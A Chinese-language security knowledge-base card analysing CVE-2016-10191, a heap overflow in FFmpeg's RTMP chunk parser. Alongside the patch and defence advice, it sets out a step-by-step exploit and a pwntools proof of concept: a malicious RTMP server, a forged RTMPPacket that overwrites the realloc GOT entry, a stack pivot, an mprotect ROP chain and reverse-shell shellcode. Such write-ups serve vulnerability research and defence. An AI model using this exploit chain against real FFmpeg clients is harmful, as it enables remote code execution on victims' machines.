---
id: binary-pwn-heap-ffmpeg-rtmp-chunk-size-mismatch-rtmppacket-got-pivot-rop
title: FFmpeg CVE-2016-10191 RTMP 堆溢出利用：同 CSID chunk 前后 size 不一致溢写 RTMPPacket 数组，伪造 data 指针任意写 GOT(realloc)=mov rsp,rax 栈迁移到堆上 mprotect+shellcode
type: scenario
domain: binary
path: binary/pwn/heap
technique: ffmpeg-rtmp-chunk-size-mismatch-rtmppacket-array-got-pivot-rop
tags:
- pwn
- heap
- heap-overflow
- ffmpeg
- rtmp
- cve-2016-10191
- got-overwrite
- stack-pivot
- rop
- shellcode
cve:
- CVE-2016-10191
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1504
  verified_at: '2026-12-22T04:39:56+08:00'
  notes: 已对照原文全文核对（原文 5 张图均为外链无法查看，卡内不依赖图内容）：CVE-2016-10191、rtmp_packet_read_one_chunk 对同一 CSID 前后 chunk 的 size 不一致不做校验、首 chunk size=0xa0 分配 buffer 后 chunk size=0x2000 仍按 chunk_size=0x80 追加写导致堆溢出、官方修复 prev_pkt[channel_id].read && size != size 日志+销毁、RTMPPacket 结构体字段、先 CSID=4 分配 RTMPPacket[20] 再 CSID=20 realloc 使数组可被覆盖、伪造 RTMPPacket 以 data=GOT[realloc]/size=0x4141/read=0x180、CSID=2 写 mov rsp,rax、CSID=63 触发 ff_rtmp_check_alloc_array→realloc 且调用前 RAX=数组地址、ROP（pop rdi/rsi/rdx + plt_mprotect(0x400000,0x1000,7) + mov [rax],rsi 逐 8 字节写 shellcode + 跳 0x400000 反弹 shell）、exp 中 create_payload/create_rtmp_packet/handle_request 发送序列与原文一致；原文只给测试环境 FFmpeg 3.2.1/Ubuntu 16.04 x64 未给受影响版本区间，未设 affected_versions 合理，confidence=medium 合理；dedup 仅 2 条 related（无界 strcpy 覆盖函数指针、pointer-field 任意写 GOT 通用堆题卡）非同链；cve 记 CVE-2016-10191；正文无赛事/出处信息
url: /docs/binary/pwn/heap/binary-pwn-heap-ffmpeg-rtmp-chunk-size-mismatch-rtmppacket-got-pivot-rop/
draft: false
kb_aliases:
- CVE-2016-10191
- FFmpeg RTMP 堆溢出
- RTMP chunk size 不一致
- RTMPPacket 数组覆盖
- rtmp_packet_read_one_chunk
- FFmpeg GOT realloc 栈迁移
---

## 一句话结论

FFmpeg 的 RTMP 解析函数 `rtmp_packet_read_one_chunk` 没有校验属于同一 Message 的前后 chunk 的 size 字段是否一致：前一个 chunk 的 size 小（如 0xa0，程序按它分配 data buffer），后一个 chunk 的 size 大（如 0x2000），`ffurl_read_complete(h, p->data + p->offset, toread)` 仍以 `toread=FFMIN(size, chunk_size)`（即 chunk_size=0x80）步长往同一 buffer 追加写，造成可控的堆溢出；溢出覆盖相邻的 `RTMPPacket` 数组（`data` 指针可控 → 任意地址写），伪造结构体把 `data` 指向 GOT 中的 `realloc`、再用一个 chunk 写入 `mov rsp, rax; ret` 的地址，最后发 CSID=63 触发 `ff_rtmp_check_alloc_array` 调 `realloc`（调用前 RAX 正好是数组起始地址）→ 栈迁移到堆上 ROP：`mprotect(0x400000,0x1000,7)` + 逐 8 字节写 shellcode 并跳过去执行，反弹 shell（CVE-2016-10191，Ubuntu 16.04 x64 / FFmpeg 3.2.1）。

## 原理

- **RTMP chunk 协议**：chunk 是 RTMP 最小发送单位，最大 chunk size 初始 0x80；一个 RTMP Message 超过 max chunk size 会被拆成多个 chunk 发送，chunk header 里的 CSID 用于对端把同一 CSID 的 chunk 重组为同一个 Message；每个 chunk 的 Message Header 都有 `size` 字段，本应是该 chunk 所属 Message 的总大小——同一 Message 的多个 chunk 该字段应一致。
- **漏洞点**（`libavformat/rtmppkt.c` 的 `rtmp_packet_read_one_chunk`）：

  ```c
  size = size - p->offset;          // size 为 chunk 中提取的 size 字段
  // 没有检查前后 size 是否一致
  toread = FFMIN(size, chunk_size); // 控制 toread 的值
  if (ffurl_read_complete(h, p->data + p->offset, toread) != toread) { ... }
  ```

  `p->data` 按第一个 chunk 的 size 分配；max chunk size=0x80 时：第一个 chunk size=0xa0 → 分配 0xa0 的 buffer，读 0x80；第二个 chunk 声称 size=0x2000 → `size - offset` 仍大于 chunk_size → `toread` 还是 0x80，`p->data + 0x80` 起继续写 0x80 字节 → 越过 0xa0 的 buffer 溢出到堆上相邻对象。
- **官方修复**：在解析处加 `if (prev_pkt[channel_id].read && size != prev_pkt[channel_id].size)` 则打日志、销毁前一个 chunk、`prev_pkt[channel_id].read = 0`。
- **被溢出的目标 `RTMPPacket`**（堆上 `RTMPPacket[20]` 数组，`prev_pkt[channel_id]`）：

  ```c
  typedef struct RTMPPacket {
      int channel_id; RTMPPacketType type; uint32_t timestamp; uint32_t ts_field;
      uint32_t extra; uint8_t *data; int size; int offset; int read;
  } RTMPPacket;
  ```

  `data` 指向该 Message 的堆上 data buffer；谁控制了 `RTMPPacket.data` 谁就有任意地址写（后续 chunk 的数据写到 data 指向的地址）。
- **堆布局操作**：先发 CSID=4 的 chunk，`ff_rtmp_check_alloc_array(prev_pkt_ptr, nb_prev_pkt, channel_id)` 分配 `RTMPPacket[20]` 数组，其下是 Message data buffer，此时数组在可溢出 chunk 的上方、溢出够不到；再发一个 CSID=20 的 chunk，`ff_rtmp_check_alloc_array` 里 `realloc` 把数组换到更大空间、数组跑到下面，溢出就能覆盖数组。
- **伪造 RTMPPacket 改 GOT**：溢出数据里构造 `RTMPPacket` 覆盖数组的第二项：`data = GOT['realloc']`（原文选 realloc，因后面触发时 RAX 会等于数组地址且会调 realloc）、`size = 0x4141`、`read = 0x180`（非 0，否则会 malloc 新 buffer 覆盖 data 指针）。随后发 CSID=2 的 chunk，其内容（`mov rsp, rax; ret` gadget 地址）就会被写到 `GOT['realloc']`。
- **栈迁移**：发 CSID=63 的 chunk 触发 `ff_rtmp_check_alloc_array` → 调用 `realloc`，调用前 RAX 正好是 RTMPPacket 数组起始地址 → GOT 里 realloc 已被改成 `mov rsp, rax; ret` → RSP 指向堆上数组起始，执行放在堆上的 ROP：`pop rdi=0x400000; pop rsi=0x1000; pop rdx=7; plt_mprotect` 把 0x400000 改成 RWX；再用 `pop rax=write_location; pop rsi=<8 字节 shellcode 片段>; mov qword ptr [rax], rsi; ret` 逐段把 shellcode 写进 0x400000，最后跳到 0x400000 执行反弹 shell 的 shellcode。
- **环境降低难度**：原文按官方教程静态编译 FFmpeg 3.2.1（Ubuntu 16.04 x64），无 PIE 等使 gadget/GOT/plt 地址固定可直接用（如 `add_esp_f8=0x6719e3`、`elf.got['realloc']`、`elf.plt['mprotect']`）。

## 触发条件

- 目标 FFmpeg 版本存在 CVE-2016-10191（原文环境 FFmpeg 3.2.1，Ubuntu 16.04 x64）；使用 FFmpeg 作为 RTMP 客户端/服务端解析对端发来的 chunk。
- 攻击者能作为 RTMP 对端发送任意构造的 chunk（例如伪造 RTMP 服务器让 ffmpeg 客户端连上来；原文由攻击者起 RTMP 恶意服务端，受害者 ffmpeg 连接）。
- 进程为非 PIE/静态编译或可预测地址布局时可直接用固定 gadget/GOT（原文环境）；有 ASLR/PIE 时需先信息泄漏另行设计。
- 堆布局需按原文步骤：先 CSID=4 分配、CSID=20 realloc 使数组落位到可溢出目标之后。

## 利用步骤

1. 搭建/伪造 RTMP 服务端：完成握手（收 C0 → 发 S0 版本号 3 + S1/S2，其中 S1 的 Server 版本号填 0 让客户端跳过校验；收 C1/C2）。
2. 发 `create_payload(0xa0, 'U'*0x80, 4)`（CSID=4，size=0xa0）分配 RTMPPacket[20] 数组 + data buffer。
3. 发 CSID=20 的 chunk 触发 realloc，将数组挪到可被溢出覆盖的位置。
4. 发 `create_payload(0x2000, data, 4)`：前 0x80 对齐、含 chunk 元数据（`p64(0x6a1)` 真实 chunk size、`p64(add_esp_f8)` 填充、"Y"*…填 RTMPPacket[0]/[1] 前半部分）→ 溢出覆盖数组。
5. 发 CSID=4 的 `0x1800` chunk：继续填充到 RTMPPacket[1]，写入伪造 `RTMPPacket(2, got_realloc, size=0x4141, read=0x180)`。
6. 发 CSID=2 的 `0x1800` chunk，内容为 `p64(mov_rsp_rax)` → 写入 GOT realloc。
7. 把 ROP（mprotect(0x400000,0x1000,7) + 用 mov [rax],rsi 写 shellcode 片段 + 跳到 0x400000）按 0x80 分片以 CSID=4 `0x2000` 包发送。
8. 发 CSID=63 的 chunk 触发 `ff_rtmp_check_alloc_array` → realloc → 栈迁移 → ROP → shellcode → 反弹 shell（原文 nc 监听 31337 收到连接）。

## PoC

原文 exp（`pwntools`，Python 2）关键结构：

```python
elf = ELF('/home/dddong/bin/ffmpeg')
gadget = lambda x: next(elf.search(asm(x, arch='amd64', os='linux')))
pop_rdi = gadget('pop rdi; ret'); pop_rsi = gadget('pop rsi; ret')
pop_rdx = gadget('pop rdx; ret'); pop_rax = gadget('pop rax; ret')
mov_rsp_rax = gadget('mov rsp, rax; ret')
mov_gadget  = gadget('mov qword ptr [rax], rsi ; ret')
got_realloc = elf.got['realloc']; plt_mprotect = elf.plt['mprotect']
shellcode_location = 0x400000
# reverse shell shellcode -> 127.0.0.1:31337（8 字节对齐填充）

def create_payload(size, data, channel_id):
    payload  = p8((1 << 6) + channel_id)   # hdr type=1 + csid
    payload += '\0\0\0'                    # ts_field
    payload += p24(size)                   # size
    payload += p8(0x00)                    # Message type
    payload += data
    return payload

def create_rtmp_packet(channel_id, write_location, size=0x4141):
    data  = p32(channel_id) + p32(0) + p32(0) + p32(0)   # channel_id/type/timestamp/ts_field
    data += p64(0) + p64(write_location)                 # extra, data -> GOT
    data += p32(size) + p32(0) + p64(0x180)              # size, offset, read
    return data

# 关键发送序列（handle_request 内）
sock.send(create_payload(0xa0, 'U'*0x80, 4))            # 分配数组
sock.send(create_payload(0xa0, 'A'*0x80, 20))           # realloc 挪动数组
sock.send(create_payload(0x2000, data, 4))              # 溢出覆盖数组
sock.send(create_payload(0x1800, data2, 4))             # 写入伪造 RTMPPacket(2, got_realloc, ...)
sock.send(create_payload(0x1800, p64(mov_rsp_rax) + 'A'*(0x80-8), 2))  # GOT[realloc]=mov rsp,rax
# 分批发送 ROP（每片 0x80，CSID=4, size 0x2000）
sock.send(create_payload(1, 'A', 63))                   # 触发 realloc -> 栈迁移
```

ROP 主体（原文）：

```python
rop  = 'AAAAAAAA' * 6
rop += p64(pop_rdi) + p64(shellcode_location)
rop += p64(pop_rsi) + p64(0x1000)
rop += p64(pop_rdx) + p64(7)
rop += p64(plt_mprotect)                 # mprotect(0x400000, 0x1000, 7)
write_location = shellcode_location
for shell in shellslices:                # 每 8 字节 shellcode 片段
    rop += p64(pop_rax) + p64(write_location)
    rop += p64(pop_rsi) + shell
    rop += p64(mov_gadget)               # mov qword ptr [rax], rsi ; ret
    write_location += 8
rop += p64(shellcode_location)           # 跳到 0x400000 执行 shellcode
```

## 变体与关联

- 同批 FFmpeg 堆溢出：CVE-2016-10190、CVE-2016-10192（原文仅提及，未分析）。
- 关联现有卡：`binary/pwn/rop` 目录的栈迁移/ROP 通用卡（`mov rsp, rax` 栈迁移与 GOT 覆写属常规 pwn 技术）；`binary/pwn/heap` 中「覆盖相邻对象函数指针/结构体」类卡（如 `binary-pwn-heap-adjacent-chunk-funcptr-overwrite`）。
- 边界：原文环境为静态编译 FFmpeg 3.2.1（非 PIE、无 ASLR 依赖）；若目标 PIE/ASLR/有 FORTIFY 等，需先泄漏地址或换利用原语；需要攻击者控制 RTMP 对端；原文提示 exp 中 `p64(0x6a1)` 的堆 chunk 真实大小「可能需要根据实际情况更改」，heap 布局可能随编译/环境变化。

## 检测与防御

- 检测：RTMP 流量中出现同一 CSID 相邻 chunk 的 size 字段前后不一致；ffmpeg 异常崩溃/段错误伴随 `RTMP packet size mismatch` 补丁日志（修补后）。
- 防御：升级 FFmpeg 到含修复提交的版本（补上 size 一致性校验）；避免用 ffmpeg 连接不可信 RTMP 源/限制出站；编译时开 PIE/ASLR/CFI/Stack Canary 等缓解；对 RTMP 解析输入做严格校验。
